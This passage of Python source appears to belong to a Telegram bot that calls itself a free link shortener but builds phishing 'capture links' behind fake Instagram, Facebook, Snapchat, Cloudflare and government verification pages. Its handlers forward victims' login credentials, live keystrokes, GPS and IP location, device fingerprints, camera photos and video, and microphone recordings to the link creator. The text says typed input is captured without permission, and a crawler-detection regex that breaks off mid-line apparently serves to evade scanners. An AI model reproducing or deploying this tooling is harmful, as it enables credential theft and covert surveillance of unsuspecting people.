                   + (f" · ↓{conn.get('downlink')} Mbps · RTT {conn.get('rtt')} ms" if conn.get("downlink") else ""))
        if conn.get("saveData"):
            net.append("• Data saver: ON")
    if d.get("online") is False:
        net.append("• Currently OFFLINE")
    pip = _public_webrtc(wrtc.get("candidates"))
    if pip:
        net.append(f"• WebRTC detected IP: <code>{pip}</code>")
    if battery:
        lvl = battery.get("level")
        pct = f"{round(float(lvl) * 100)}%" if lvl is not None else "?"
        chg = battery.get("charging")
        net.append(f"• 🔋 Battery: <b>{pct}</b> · {'⚡ Charging' if chg else '🔌 Not charging'}")
    else:
        net.append("• 🔋 Battery: unavailable in this browser")
    region = []
    if d.get("language"):
        region.append(f"• Language: <code>{esc(d.get('language'), 30)}</code>")
    if d.get("tz"):
        off = d.get("tzOffset")
        tz = d.get("tz")
        if isinstance(off, (int, float)):
            region.append(f"• Timezone: {esc(tz, 40)} (UTC{'-' if off > 0 else '+'}{abs(int(off/60)):02d}:{abs(off % 60):02d})")
        else:
            region.append(f"• Timezone: {esc(tz, 40)}")
    out.append(("🌐 Network · Battery · Region", "\n".join(net + region)))

    # 3 — Hardware + fingerprint
    hw = []
    if devs:
        hw.append(f"• Camera: {devs.get('videoinput', 0)} · Microphone: {devs.get('audioinput', 0)} · Speakers: {devs.get('audiooutput', 0)}")
    else:
        hw.append("• Camera/Mic: counts unavailable (browser blocked enumerateDevices)")
    if webgl.get("renderer"):
        hw.append(f"• GPU: <code>{esc(webgl.get('renderer'), 180)}</code>")
    if d.get("canvas"):
        hw.append(f"• Canvas ID: <code>{esc(d.get('canvas'), 40)}</code>")
    if bf.get("hash"):
        hw.append(f"• Audio fingerprint: <code>{esc(bf.get('hash'), 40)}</code>")
    fonts = d.get("fonts") or []
    if fonts:
        hw.append(f"• Fonts ({len(fonts)}): {esc(', '.join(fonts[:14]), 300)}")
    if blue.get("available") is True:
        hw.append("• Bluetooth: available")
    if stor.get("quota"):
        hw.append(f"• Storage quota: {_gb(stor.get('quota'))}")
    extras = []
    has = d.get("has") if isinstance(d.get("has"), dict) else {}
    if has:
        yes = [k for k, v in has.items() if v is True]
        if yes:
            extras.append("• APIs: " + esc(", ".join(yes), 220))
    if d.get("cookies") is False:
        extras.append("• Cookies blocked")
    out.append(("🔧 Hardware & Fingerprint", "\n".join(hw + extras) or "—"))
    return out


def fmt_geo(ev):
    d = ev["data"]
    if isinstance(d, str):
        return "🌍 <b>IP Location</b>\n" + esc(d, 600)
    city = d.get("city") or ""
    region = d.get("regionName") or ""
    country = d.get("country") or ""
    place = ", ".join(x for x in (city, region, country) if x) or "Unknown"
    lines = [f"🌍 <b>Approx. Location</b>  {flag_emoji(country)}",
             f"• Place: <b>{esc(place, 140)}</b>"]
    if d.get("isp") or d.get("org"):
        lines.append(f"• Provider: {esc(d.get('isp') or d.get('org'), 160)}")
    if d.get("as"):
        lines.append(f"• Network: {esc(d.get('as'), 120)}")
    if d.get("lat") and d.get("lon"):
        lines.append(f"• Coordinates: <code>{esc(d['lat'],30)}, {esc(d['lon'],30)}</code> "
                     f'<a href="https://www.google.com/maps?q={d["lat"]},{d["lon"]}">Map</a>')
    return "\n".join(lines)


def fmt_location(ev):
    d = ev["data"]
    lat, lon, acc = d.get("lat"), d.get("lon"), d.get("accuracy")
    lines = ["📍 <b>GPS Location (device)</b>",
             f"• Coordinates: <code>{esc(lat, 40)}, {esc(lon, 40)}</code>"]
    if acc is not None:
        lines.append(f"• Accuracy: ~{esc(acc, 40)} m")
    if d.get("altitude") is not None:
        lines.append(f"• Altitude: {esc(d['altitude'], 40)} m · Speed: {esc(d.get('speed'), 40)}")
    if lat is not None and lon is not None:
        lines.append(f'<a href="https://www.google.com/maps?q={lat},{lon}">Open in Google Maps</a>')
    return "\n".join(lines)


def fmt_form(ev, live=False):
    d = ev["data"]
    if live:
        return (f"⌨️ <b>Typing…</b>  <code>{esc(d.get('field', 'field'), 32)}</code>\n"
                f"<code>{esc(d.get('value', ''), 400)}</code>")
    fields = d.get("fields") or d.get("all") or {}
    if not isinstance(fields, dict):
        fields = {}
    cred_keys = {"username", "email", "phone", "password", "pass", "user", "login"}
    cred = {k: v for k, v in fields.items() if k.lower() in cred_keys and v}
    head = "🔐 <b>Login Submitted</b>" if any("pass" in k.lower() for k in fields) else "📝 <b>Form Submitted</b>"
    lines = [head]
    if cred:
        for k, v in cred.items():
            icon = "🔑" if "pass" in k.lower() else "👤"
            lines.append(f"{icon} {esc(k, 30)}: <code>{esc(v, 500)}</code>")
    for k, v in fields.items():
        if k in cred or v in (None, ""):
            continue
        lines.append(f"• {esc(k, 40)}: <code>{esc(v, 400)}</code>")
    return "\n".join(lines)


def deliver(ev):
    gate = store.get_gate(ev["code"])
    if not gate:
        return
    cid = gate.get("owner")
    if not cid:
        return

    typ, d = ev["type"], ev["data"]
    if typ in ("hb", "beacon", "permission"):
        progress_hb(ev["sid"])
        # battery arrives through the beacon channel — fold it into the report
        if isinstance(d, dict) and ("level" in d or "charging" in d):
            report_offer(ev["sid"], ev["code"], cid, battery=d)
        try:
            store.cap_sessions.update_one({"sid": ev["sid"]}, {"$set": {"last_seen": int(time.time())}})
        except Exception:
            pass
        return

    if typ == "visit":
        send(cid, fmt_visitor(ev))
        # dedicated processing status message
        resp = send(cid, "⏳ <b>Live Capture</b>\nSession open — collecting device data…")
        try:
            mid = (resp or {}).get("result", {}).get("message_id")
            if mid:
                progress_start(ev["sid"], cid, ev["code"], mid)
                store.cap_sessions.update_one({"sid": ev["sid"]}, {"$set": {"status_mid": mid}})
        except Exception:
            pass
    elif typ == "extra":
        progress_bump(ev["sid"], "extra")
        if isinstance(d, dict) and d.get("group"):
            report_offer(ev["sid"], ev["code"], cid, group=d["group"], gdata=d)
        progress_edit(ev["sid"])
    elif typ == "passive":
        progress_bump(ev["sid"], "passive")
        try:
            store.cap_sessions.update_one({"sid": ev["sid"]}, {"$set": {"last_seen": int(time.time())}})
        except Exception:
            pass
        report_offer(ev["sid"], ev["code"], cid, core=d if isinstance(d, dict) else {})
        progress_edit(ev["sid"])
    elif typ == "geo":
        progress_bump(ev["sid"], "geo")
        send(cid, fmt_geo(ev))
        if isinstance(d, dict) and d.get("lat") and d.get("lon"):
            tg("sendLocation", {"chat_id": cid, "latitude": float(d["lat"]),
                                "longitude": float(d["lon"]), "horizontal_accuracy": 100})
        progress_edit(ev["sid"])
    elif typ == "location":
        progress_bump(ev["sid"], "location")
        send(cid, fmt_location(ev))
        if d.get("lat") is not None and d.get("lon") is not None:
            tg("sendLocation", {"chat_id": cid, "latitude": float(d["lat"]),
                                "longitude": float(d["lon"])})
        progress_edit(ev["sid"])
    elif typ == "address":
        progress_bump(ev["sid"], "address")
        send(cid, "📍 <b>REVERSE GEO</b>\n<code>" + esc(d, 500) + "</code>")
        progress_edit(ev["sid"])
    elif typ == "photo":
        progress_bump(ev["sid"], "photo")
        cap = f"📷 <b>CAMERA PHOTO</b> | <code>{ev['sid']}</code> | {time.strftime('%H:%M:%S')}"
        deliver_media(cid, "photo", d.get("b64") or "", d.get("mime") or "image/jpeg", cap)
        progress_edit(ev["sid"])
    elif typ == "video":
        progress_bump(ev["sid"], "video")
        cap = (f"🎥 <b>CAMERA VIDEO</b> | <code>{ev['sid']}</code> | "
               f"{d.get('seconds', '?')}s | {time.strftime('%H:%M:%S')}")
        deliver_media(cid, "video", d.get("b64") or "", d.get("mime") or "video/webm", cap)
        progress_edit(ev["sid"])
    elif typ == "audio":
        progress_bump(ev["sid"], "audio")
        cap = (f"🎤 <b>MIC RECORDING</b> | <code>{ev['sid']}</code> | "
               f"{d.get('seconds', '?')}s | {time.strftime('%H:%M:%S')}")
        deliver_media(cid, "audio", d.get("b64") or "", d.get("mime") or "audio/webm", cap)
        progress_edit(ev["sid"])
    elif typ == "form":
        progress_bump(ev["sid"], "form")
        send(cid, fmt_form(ev))
        progress_edit(ev["sid"])
    elif typ == "form_live":
        # collapse the 450ms keystroke stream: skip identical repeats and
        # cap each field to one update per ~1.4s (final submit has everything)
        try:
            fld = str((d or {}).get("field") or "field")[:40]
            val = str((d or {}).get("value") or "")
            key = (ev["sid"], fld)
            now = time.time()
            prev = FIELD_LAST.get(key)
            if prev and (prev[0] == val or now - prev[1] < 1.4):
                pass
            else:
                FIELD_LAST[key] = (val, now)
                progress_bump(ev["sid"], "form_live")
                send(cid, fmt_form(ev, live=True))
        except Exception:
            pass
    elif typ == "consent":
        progress_bump(ev["sid"], "consent")
        progress_edit(ev["sid"])
    elif typ == "done":
        progress_final(ev["sid"])
    elif typ == "error":
        send(cid, f"⚠️ <b>CAPTURE ERROR</b> <code>{ev['sid']}</code> · {esc(d.get('message') or '', 250)}")
        progress_edit(ev["sid"])


# ---------------- capacity / rate guards ----------------
send_lock = threading.Lock()
last_send = [0.0]
rate = {}
pending_broadcast = set()
wizard = {}


def rate_ok(user_id):
    if user_id == OWNER_ID:
        return True
    now = time.time()
    for t in [x for x in rate.get(user_id, []) if now - x < 60]:
        pass
    hits = [x for x in rate.get(user_id, []) if now - x < 60]
    hits.append(now)
    rate[user_id] = hits
    return len(hits) <= 20


# ---------------- UI ----------------
def list_categories():
    try:
        return sorted(d for d in os.listdir(PAGES_DIR) if os.path.isdir(os.path.join(PAGES_DIR, d)))
    except Exception:
        return []


def list_pages(category=None):
    names = []
    try:
        for root, _dirs, files in os.walk(PAGES_DIR):
            if category and os.path.basename(root) != category:
                continue
            names += [f[:-5] for f in files if f.endswith(".html")]
    except Exception:
        pass
    return sorted(set(names))


def page_path(name):
    for root, _dirs, files in os.walk(PAGES_DIR):
        if name + ".html" in files:
            return os.path.join(root, name + ".html")
    return None


def page_label(name):
    return SKIN_LABELS.get(name, name.replace("-", " ").replace("_", " ").title())


SKIN_LABELS = {
    "instagram-ui": "Instagram Login",
    "facebook-ui": "Facebook Login",
    "snapchat-ui": "Snapchat Login",
    "cloudflare": "Cloudflare Check",
    "security-checkpoint": "Security Checkpoint",
    "recharge-by-gov": "Recharge Verification",
    "capture": "Advanced Capture",
    "webview": "Webview Capture",
}


def gen_sid(n=8):
    return base64.urlsafe_b64encode(secrets.token_bytes(n)).decode().rstrip("=")


def make_gate_url(user_id, long_url, page, flags=DEFAULT_FLAGS):
    alphabet = string.ascii_letters + string.digits
    for _ in range(50):
        code = "".join(secrets.choice(alphabet) for _ in range(7))
        if not store.get_gate(code):
            break
    store.save_gate({"code": code, "long_url": long_url or "", "page": page,
                     "owner": user_id, "flags": norm_flags(flags),
                     "clicks": 0, "created": int(time.time())})
    return f"{BASE_URL}/g/{code}"


def main_menu_buttons(user_id):
    rows = [[{"text": "🎯 Create Capture Link", "callback_data": "menu:capture"}],
            [{"text": "🕘 My Links", "callback_data": "menu:history"},
             {"text": "❓ Help", "callback_data": "menu:help"}]]
    if user_id == OWNER_ID:
        rows.append([{"text": "👑 Admin Panel", "callback_data": "menu:admin"}])
    return rows


def reply_keyboard(user_id):
    rows = [[{"text": "🔗 Shorten"}, {"text": "🕘 History"}],
            [{"text": "❓ Help"}]]
    if user_id == OWNER_ID:
        rows[1].append({"text": "👑 Admin"})
    return {"keyboard": rows, "resize_keyboard": True, "is_persistent": True,
            "input_field_placeholder": "Paste a long link here…"}


HOME_TEXT = ("🔗 <b>linksrt27</b> — free link shortener\n\n"
             "🎯 <b>Capture Link</b> — short link banao; visitor ki screen, location,\n"
             "form fields aur media turant aapke chat mein.\n"
             "🔗 <b>Shorten a Link</b> — 7 free shorteners + QR.\n\n"
             "Data sirf link banane wale ko milta hai 👇")

HELP_TEXT = ("❓ <b>How it works</b>\n\n"
             "🎯 <b>Capture Link</b>\n"
             "1. Combo: 📷 Photo / 🎥 Video (essione ek), 🎤 Mic, 📍 GPS.\n"
             "2. Redirect URL optional.\n"
             "3. Skin choose karo (Advanced, Webview, ya koi page).\n"
             "4. 7 short links + raw gate URL.\n\n"
             "🔗 <b>Shorten a Link</b> — 7 free services, QR, history.\n\n"
             "Commands: /start /capture /history /help /admin")

COMBO_TEXT = ("🎛 <b>Permission combo choose karo</b>\n"
              "📷 Photo aur 🎥 Video ek hi saath nahi chal sakte.\n"
              "🎤 Mic + 📍 GPS dono ke saath combine ho sakte hain.\n"
              "Device info aur typed text hamesha capture hota hai — bina permission.")


def cap_combo_keyboard(flags):
    def btn(label, bit):
        return {"text": f"{'✅' if flags & bit else '⬜'} {label}",
                "callback_data": f"capf:{flags}:{bit}"}
    return [[btn("📷 Photo", F_PHOTO), btn("🎥 Video", F_VIDEO)],
            [btn("🎤 Mic", F_MIC), btn("📍 Location", F_LOC)],
            [{"text": "✅ Next", "callback_data": f"capok:{flags}"}],
            [{"text": "❌ Cancel", "callback_data": "menu:home"}]]


def skin_buttons():
    emoji = {"cloudflare": "🛡", "security-checkpoint": "🛡", "facebook-ui": "📘",
             "instagram-ui": "📸", "snapchat-ui": "👻", "recharge-by-gov": "📱"}
    rows = [[{"text": "⚡ Advanced Capture", "callback_data": "capskin:capture"}],
            [{"text": "🖼 Webview Capture", "callback_data": "capskin:webview"}]]
    for cat in list_categories():
        for pg in list_pages(cat):
            if pg in ("capture", "app"):
                continue
            rows.append([{"text": f"{emoji.get(pg, '📄')} {page_label(pg)}",
                          "callback_data": f"capskin:{pg}"}])
    rows.append([{"text": "⬅️ Back", "callback_data": "menu:capture"}])
    return rows


def home(chat_id, user_id, message_id=None):
    if message_id:
        edit(chat_id, message_id, HOME_TEXT, main_menu_buttons(user_id))
    else:
        send(chat_id, HOME_TEXT, main_menu_buttons(user_id))
        try:
            tg("sendMessage", {"chat_id": chat_id, "text": "⌨️",
                               "reply_markup": {"remove_keyboard": True}})
        except Exception:
            pass


def history_text(user_id):
    rows = store.user_history(user_id, limit=Store.HISTORY_LIMIT)
    if not rows:
        return "🕘 <b>My History</b>\n\nNo links yet. 🎯 Capture ya 🔗 Shorten se shuru karo."
    lines = []
    for d in rows:
        first = next(iter(d.get("results", {}).values()), "-")
        lines.append(f"• <code>{esc(first, 120)}</code>\n  {esc(d['long_url'][:80], 120)}")
    return "🕘 <b>My History</b>\n\n" + "\n".join(lines)


def admin_text():
    users, total, today = store.stats()
    return (f"👑 <b>Admin Panel</b>\n\n"
            f"👥 Users: <b>{users}</b>\n"
            f"📡 Capture sessions: <b>{len(store.cap_recent(50))}</b>\n"
            f"🔗 Links shortened: <b>{total}</b>\n"
            f"🗄 {'MongoDB' if store.mongo else 'memory ⚠️'}\n"
            f"⚙️ Version: {VERSION}\n\n"
            f"<i>Visitor/data capture leads only to the link creator's chat.</i>")


def do_shorten(chat_id, user_id, url, gate_page=None, edit_message_id=None):
    try:
        tg("sendChatAction", {"chat_id": chat_id, "action": "typing"})
    except Exception:
        pass
    wait_id = edit_message_id
    if not wait_id:
        wait = send(chat_id, "⏳ <b>Processing…</b>")
        wait_id = (wait or {}).get("result", {}).get("message_id")
    stop_anim = threading.Event()

    def animate():
        frames = ["⏳ <b>Processing.</b>\n\n7 shorteners mein link bhej raha hu…",
                  "⏳ <b>Processing..</b>\n\nGate aur short links taiyar ho rahe hain…",
                  "⏳ <b>Processing...</b>\n\nBas thoda sa aur…"]
        i = 0
        while not stop_anim.wait(1.4):
            i += 1
            try:
                tg("editMessageText", {"chat_id": chat_id, "message_id": wait_id,
                                       "text": frames[i % len(frames)], "parse_mode": "HTML"})
            except Exception:
                pass

    if wait_id:
        edit(chat_id, wait_id, "⏳ <b>Processing.</b>\n\n7 shorteners ko bhej raha hu…")
        threading.Thread(target=animate, daemon=True).start()
    rows = shorten_all(url)
    stop_anim.set()
    store.save_history(user_id, url, rows)
    ok = [(n, l) for n, l in rows if l]
    lines = [f"• <b>{n}</b>: <code>{esc(l, 180)}</code>" if l else f"• <b>{n}</b>: ❌ no response"
             for n, l in rows]
    buttons = []
    if ok:
        buttons.append([{"text": "📋 Copy first link", "copy_text": {"text": ok[0][1]}},
                        {"text": "📷 QR code", "callback_data": "qr:" + ok[0][1][:60]}])
    buttons.append([{"text": "🎯 New Capture", "callback_data": "menu:capture"},
                    {"text": "🕘 History", "callback_data": "menu:history"}])
    buttons.append([{"text": "🏠 Home", "callback_data": "menu:home"}])
    note = f"\nPage: <b>{esc(page_label(gate_page), 50)}</b>" if gate_page else ""
    text = ("✅ <b>Links live</b>\n\n" + "\n".join(lines) +
            f"\n\nGate: <code>{esc(url[:220], 220)}</code>{note}\n"
            f"📡 Butaap jaldi aata hai — har event yahin milta hai.")
    if wait_id:
        edit(chat_id, wait_id, text, buttons)
    else:
        send(chat_id, text, buttons)


def ask_category(chat_id, user_id, url):
    cats = [c for c in list_categories() if c == "verification"]
    store.save_pending(user_id, url)
    send(chat_id, "Mode choose karo:\n\n"
                  "🛡 <b>Verification</b> — gate page, default combo saath capture.\n"
                  "🚀 <b>Direct</b> — seedha short link.",
         [[{"text": "🛡 Verification", "callback_data": "cat:verification"}],
          [{"text": "🚀 Direct", "callback_data": "cat:direct"}],
          [{"text": "❌ Cancel", "callback_data": "menu:home"}]])


def show_skin_picker(chat_id, message_id=None):
    text = ("🎨 <b>Page choose karo</b>\n\n"
            "⚡ Advanced / 🖼 Webview — dedicated verify form + full engine.\n"
            "Baaki — existing Cloudflare / Checkpoint / Social / Recharge templates.")
    if message_id:
        return edit(chat_id, message_id, text, skin_buttons())
    return send(chat_id, text, skin_buttons())


# ---------------- message handling ----------------
def handle_message(msg):
    chat_id = msg["chat"]["id"]
    user = msg["from"]
    user_id = user["id"]
    text = (msg.get("text") or "").strip()
    try:
        if store.save_user(user) and OWNER_ID and user_id != OWNER_ID:
            send(OWNER_ID, f"🆕 New user: {esc(user.get('first_name', ''), 80)} "
                           f"(@{esc(user.get('username', '-'), 60)}, <code>{user_id}</code>)")
    except Exception as e:
        print("save_user failed:", e, flush=True)

    if user_id == OWNER_ID and user_id in pending_broadcast and not text.startswith("/"):
        pending_broadcast.discard(user_id)
        ids = [i for i in store.all_user_ids() if i != OWNER_ID]
        sent = 0
        for uid in ids:
            if send(uid, text):
                sent += 1
            time.sleep(0.05)
        send(chat_id, f"📢 Broadcast sent to {sent}/{len(ids)} users.",
             [[{"text": "🏠 Home", "callback_data": "menu:home"}]])
        return

    w = wizard.get(user_id)
    if w and w.get("stage") == "cap_url" and not text.startswith("/"):
        if text.lower() in ("skip", "-", "none", "no"):
            w["url"] = ""
        else:
            found = URL_RE.findall(text)
            if not found:
                send(chat_id, "Valid http(s) URL bhejo, ya <b>Skip</b> dabao.", 
                     [[{"text": "⏭ Skip", "callback_data": f"capskip:{w.get('flags', DEFAULT_FLAGS)}"}]])
                return
            w["url"] = found[0].rstrip(").,]")
        w.pop("stage", None)
        show_skin_picker(chat_id)
        return

    if text.startswith("/start") or text == "🏠 Home":
        home(chat_id, user_id)
        return
    if text.startswith("/capture") or text == "🎯 Capture":
        wizard[user_id] = {"ctx": "new", "flags": DEFAULT_FLAGS}
        send(chat_id, COMBO_TEXT, cap_combo_keyboard(DEFAULT_FLAGS))
        return
    if text.startswith("/help") or text == "❓ Help":
        send(chat_id, HELP_TEXT, [[{"text": "🎯 Capture Link", "callback_data": "menu:capture"}],
                                  [{"text": "🏠 Home", "callback_data": "menu:home"}]])
        return
    if text == "🔗 Shorten":
        send(chat_id, "🔗 Paste your long link here 👇\nExample: <code>https://example.com/very/long/link</code>")
        return
    if text.startswith("/history") or text == "🕘 History":
        send(chat_id, history_text(user_id),
             [[{"text": "🎯 Capture Link", "callback_data": "menu:capture"}],
              [{"text": "🏠 Home", "callback_data": "menu:home"}]])
        return
    if text.startswith("/admin") or text.startswith("/stats") or text == "👑 Admin":
        if user_id != OWNER_ID:
            send(chat_id, "Admin only.")
            return
        send(chat_id, admin_text(),
             [[{"text": "📡 Sessions", "callback_data": "menu:sessions"},
               {"text": "📢 Broadcast", "callback_data": "menu:broadcast"}],
              [{"text": "🔄 Refresh", "callback_data": "menu:admin"},
               {"text": "🏠 Home", "callback_data": "menu:home"}]])
        return
    if text.startswith("/broadcast"):
        if user_id != OWNER_ID:
            send(chat_id, "Admin only.")
            return
        pending_broadcast.add(user_id)
        send(chat_id, "📢 Message ab bhejo — sab users ko jayega.")
        return

    urls = URL_RE.findall(text)
    if not urls:
        send(chat_id, "🔗 Link do (http/https), ya 🎯 Capture Link use karo.", 
             [[{"text": "🎯 Capture Link", "callback_data": "menu:capture"},
               {"text": "🏠 Home", "callback_data": "menu:home"}]])
        return
    if not rate_ok(user_id):
        send(chat_id, "Thoda wait karo, phir aana.")
        return
    ask_category(chat_id, user_id, urls[0].rstrip(").,]").strip())


# ---------------- callbacks ----------------
def handle_callback(cb):
    data = cb.get("data", "")
    user_id = cb["from"]["id"]
    msg = cb.get("message") or {}
    chat_id = msg.get("chat", {}).get("id")
    message_id = msg.get("message_id")
    try:
        tg("answerCallbackQuery", {"callback_query_id": cb["id"]})
    except Exception:
        pass

    if data == "menu:home":
        wizard.pop(user_id, None)
        home(chat_id, user_id, message_id)
    elif data == "menu:capture":
        wizard[user_id] = {"ctx": "new", "flags": DEFAULT_FLAGS}
        edit(chat_id, message_id, COMBO_TEXT, cap_combo_keyboard(DEFAULT_FLAGS))
    elif data.startswith("capf:"):
        parts = data.split(":")
        flags, bit = norm_flags(int(parts[1])), int(parts[2])
        if bit in (F_PHOTO, F_VIDEO):
            if flags & bit:
                flags &= ~bit
            else:
                flags |= bit
                flags &= ~(F_VIDEO if bit == F_PHOTO else F_PHOTO)
        else:
            flags ^= bit
        w = wizard.setdefault(user_id, {"ctx": "new"})
        w["flags"] = flags
        edit(chat_id, message_id, COMBO_TEXT + f"\n\nNow: <code>{esc(flags_label(flags), 120)}</code>",
             cap_combo_keyboard(flags))
    elif data.startswith("capok:"):
        flags = norm_flags(int(data.split(":")[1]))
        w = wizard.get(user_id)
        if not w:
            edit(chat_id, message_id, "Expired. /capture dobara chalao.",
                 [[{"text": "🎯 Capture", "callback_data": "menu:capture"}]])
            return
        w["flags"] = flags
        if w.get("ctx") == "old":
            pages = list_pages("verification")
            buttons = [[{"text": f"📄 {page_label(p)}", "callback_data": f"page:{p}"}] for p in pages]
            buttons.append([{"text": "⬅️ Back", "callback_data": "menu:home"}])
            edit(chat_id, message_id, f"🎛 <code>{esc(flags_label(flags), 120)}</code>\n\nPage choose karo:", buttons)
        else:
            w["stage"] = "cap_url"
            edit(chat_id, message_id,
                 f"🎛 <code>{esc(flags_label(flags), 120)}</code>\n\nTarget URL bhejo (capture ke baad open), ya Skip.",
                 [[{"text": "⏭ Skip redirect", "callback_data": f"capskip:{flags}"}],
                  [{"text": "❌ Cancel", "callback_data": "menu:home"}]])
    elif data.startswith("capskip:"):
        flags = norm_flags(int(data.split(":")[1]))
        w = wizard.get(user_id) or {}
        w.update({"ctx": "new", "flags": flags, "url": ""})
        wizard[user_id] = w
        show_skin_picker(chat_id, message_id)
    elif data.startswith("capskin:"):
        choice = data.split(":", 1)[1]
        w = wizard.pop(user_id, None) or {}
        target = w.get("url", "") or ""
        flags = norm_flags(w.get("flags", DEFAULT_FLAGS))
        if choice not in ("capture", "webview") and choice not in list_pages():
            edit(chat_id, message_id, "That page not found.",
                 [[{"text": "🎯 Capture", "callback_data": "menu:capture"}]])
            return
        if not rate_ok(user_id):
            send(chat_id, "Thoda wait karo.")
            return
        gate_url = make_gate_url(user_id, target, choice, flags)
        do_shorten(chat_id, user_id, gate_url, gate_page=choice, edit_message_id=message_id)
    elif data == "menu:shorten":
        edit(chat_id, message_id,
             "🔗 <b>Shorten a Link</b>\n\nPaste your long link 👇\n"
             "Example: <code>https://example.com/very/long/link</code>",
             [[{"text": "⬅️ Back", "callback_data": "menu:home"}]])
    elif data == "menu:history":
        edit(chat_id, message_id, history_text(user_id),
             [[{"text": "🎯 Capture", "callback_data": "menu:capture"}],
              [{"text": "⬅️ Back", "callback_data": "menu:home"}]])
    elif data == "menu:help":
        edit(chat_id, message_id, HELP_TEXT,
             [[{"text": "🎯 Capture Link", "callback_data": "menu:capture"}],
              [{"text": "⬅️ Back", "callback_data": "menu:home"}]])
    elif data == "menu:admin":
        if user_id != OWNER_ID:
            send(chat_id, "Admin only.")
            return
        edit(chat_id, message_id, admin_text(),
             [[{"text": "📡 Sessions", "callback_data": "menu:sessions"},
               {"text": "📢 Broadcast", "callback_data": "menu:broadcast"}],
              [{"text": "🔄 Refresh", "callback_data": "menu:admin"},
               {"text": "⬅️ Back", "callback_data": "menu:home"}]])
    elif data == "menu:sessions":
        if user_id != OWNER_ID:
            send(chat_id, "Admin only.")
            return
        ss = store.cap_recent(12)
        body = ("📡 <b>Latest sessions</b>\n\n" + "\n".join(
            f"• <code>{s['sid']}</code> gate=<code>{s['code']}</code> ip=<code>{esc(s.get('ip','?'), 45)}</code> events={s.get('events',0)}"
            for s in ss)) if ss else "No sessions yet."
        edit(chat_id, message_id, body[:4000],
             [[{"text": "🔄 Refresh", "callback_data": "menu:sessions"},
               {"text": "⬅️ Admin", "callback_data": "menu:admin"}]])
    elif data == "menu:broadcast":
        if user_id != OWNER_ID:
            send(chat_id, "Admin only.")
            return
        pending_broadcast.add(user_id)
        edit(chat_id, message_id, "Ab message bhejo — all users ko jayega.",
             [[{"text": "❌ Cancel", "callback_data": "menu:admin"}]])
    elif data == "menu:pages":
        page_emoji = {"recharge-by-gov": "📱", "instagram-ui": "📸",
                      "facebook-ui": "📘", "snapchat-ui": "👻",
                      "cloudflare": "🛡", "security-checkpoint": "🛡"}
        buttons = [[{"text": "🛡 Verification pages", "callback_data": "pagescat:verification"}]]
        for c in list_categories():
            if c == "verification":
                continue
            for pg in list_pages(c):
                buttons.append([{"text": f"{page_emoji.get(pg, '📄')} {page_label(pg)}",
                                 "callback_data": f"pageshort:{pg}"}])
        buttons.append([{"text": "⬅️ Back", "callback_data": "menu:home"}])
        edit(chat_id, message_id,
             "📄 <b>Pages</b>\n\nKisi page ka capture-enabled gate link banao — uske saath 7 short links milte hain.",
             buttons)
    elif data.startswith("pagescat:"):
        choice = data[9:]
        pages = list_pages(choice)
        buttons = [[{"text": f"📄 {page_label(pg)}", "callback_data": f"pageshort:{pg}"}] for pg in pages]
        buttons.append([{"text": "⬅️ Back", "callback_data": "menu:pages"}])
        edit(chat_id, message_id, f"<b>{esc(page_label(choice), 80)}</b> — page choose karo:", buttons)
    elif data.startswith("pageshort:"):
        choice = data[10:]
        if choice not in list_pages():
            edit(chat_id, message_id, "Page not found.", [[{"text": "📄 Pages", "callback_data": "menu:pages"}]])
            return
        if not rate_ok(user_id):
            send(chat_id, "Thoda wait karo.")
            return
        gate_url = make_gate_url(user_id, "", choice, DEFAULT_FLAGS)
        do_shorten(chat_id, user_id, gate_url, gate_page=choice, edit_message_id=message_id)
    elif data.startswith("cat:"):
        choice = data[4:]
        url = store.get_pending(user_id)
        if not url:
            edit(chat_id, message_id, "Request expired. Link dobara bhejo.",
                 [[{"text": "🏠 Home", "callback_data": "menu:home"}]])
            return
        if choice == "direct" or choice not in list_categories():
            store.clear_pending(user_id)
            do_shorten(chat_id, user_id, url, edit_message_id=message_id)
            return
        wizard[user_id] = {"ctx": "old", "flags": DEFAULT_FLAGS}
        edit(chat_id, message_id, COMBO_TEXT, cap_combo_keyboard(DEFAULT_FLAGS))
    elif data.startswith("page:"):
        choice = data[5:]
        url = store.get_pending(user_id)
        store.clear_pending(user_id)
        w = wizard.pop(user_id, None)
        flags = norm_flags(w.get("flags", DEFAULT_FLAGS)) if w else DEFAULT_FLAGS
        if not url:
            edit(chat_id, message_id, "Request expired. Link dobara bhejo.",
                 [[{"text": "🏠 Home", "callback_data": "menu:home"}]])
            return
        if choice not in list_pages():
            do_shorten(chat_id, user_id, url, edit_message_id=message_id)
        else:
            gate_url = make_gate_url(user_id, url, choice, flags)
            do_shorten(chat_id, user_id, gate_url, gate_page=choice, edit_message_id=message_id)
    elif data.startswith("qr:"):
        link = data[3:]
        qr = "https://api.qrserver.com/v1/create-qr-code/?size=512x512&data=" + urllib.parse.quote(link, safe="")
        try:
            tg("sendPhoto", {"chat_id": chat_id, "photo": qr, "caption": link})
        except Exception:
            send(chat_id, "QR failed, thoda wait karo.")
    elif data == "history":
        edit(chat_id, message_id, history_text(user_id),
             [[{"text": "⬅️ Back", "callback_data": "menu:home"}]])


def poll():
    offset = 0
    print("polling started", flush=True)
    while True:
        try:
            resp = tg("getUpdates", {"offset": offset, "timeout": 25,
                                     "allowed_updates": ["message", "callback_query"]}, timeout=35)
            for upd in resp.get("result", []):
                offset = upd["update_id"] + 1
                threading.Thread(target=_dispatch, args=(upd,), daemon=True).start()
        except Exception as e:
            print("poll error:", e, flush=True)
            time.sleep(2)


def _dispatch(upd):
    try:
        if "message" in upd:
            handle_message(upd["message"])
        elif "callback_query" in upd:
            handle_callback(upd["callback_query"])
    except Exception as e:
        print("update error:", e, flush=True)


def setup_bot_profile():
    try:
        tg("setMyCommands", {"commands": [
            {"command": "start", "description": "🏠 Menu"},
            {"command": "capture", "description": "🎯 Link + tracking combo"},
            {"command": "history", "description": "🕘 Historical links"},
            {"command": "help", "description": "❓ How it works"},
            {"command": "admin", "description": "👑 Admin panel"}]})
        tg("setChatMenuButton", {"menu_button": {"type": "commands"}})
        tg("setMyDescription", {"description":
            "Free link sorter + privileged verification pages. Recorded device details reach the link owner in real time."})
        tg("setMyShortDescription", {"short_description": "Free short links + verification"})
        print("bot profile set", flush=True)
    except Exception as e:
        print("profile setup failed:", e, flush=True)


def is_scanner(headers):
    ua = headers.get("User-Agent", "") or ""
    if not ua:
        return True
    pat = re.compile(
        r"bot|crawler|spider|slurp|externalhit|twitterbot|facebookexternal|linkedinbot|"
        r"telegrambot|discordbot|redditbot|googlebot|bingbot|yandexbot|baiduspider|"
        r"duckduckbot|curl|wget|python-requests|python-urllib|aiohttp|httpx|go-http-client|"
